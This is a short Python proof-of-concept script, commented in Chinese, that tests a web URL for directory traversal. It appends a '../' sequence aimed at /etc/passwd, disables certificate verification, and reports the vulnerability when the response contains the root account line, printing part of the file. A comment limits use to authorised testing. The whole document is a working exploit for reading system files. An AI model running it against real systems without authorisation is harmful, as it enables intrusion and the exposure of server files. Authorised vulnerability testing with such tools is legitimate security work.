import requests
from urllib3.exceptions import InsecureRequestWarning

# 禁用 SSL 警告（针对自签名证书的目标）
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

def check_directory_traversal(target_url):
    """
    验证目标 URL 是否存在目录遍历漏洞
    """
    # 1. 定义漏洞利用的 Payload (尝试读取 Linux 系统密码文件)
    payload = "/../../../../../../../../etc/passwd"
    test_url = f"{target_url.rstrip('/')}{payload}"
    
    print(f"[*] 正在测试: {test_url}")
    
    try:
        # 2. 发送请求
        # 设置超时防止程序挂死，verify=False 跳过证书检查
        response = requests.get(test_url, timeout=10, verify=False)
        
        # 3. 验证逻辑 (核心步奏)
        # 检查响应码是否为 200，并且内容中是否包含 Linux 用户文件的特征字段 "root:x:0:0:"
        if response.status_code == 200 and "root:x:0:0:" in response.text:
            print(f"[+] 发现漏洞! 目标存在目录遍历。")
            print(f"[+] 响应内容截取:\n{response.text[:100]}...")
            return True
        else:
            print("[-] 未检测到漏洞。")
            return False
            
    except Exception as e:
        print(f"[!] 连接发生错误: {e}")
        return False

if __name__ == "__main__":
    # 使用示例（请仅在授权的测试环境下使用）
    target = "http://example.com/view_file?path="
    check_directory_traversal(target)
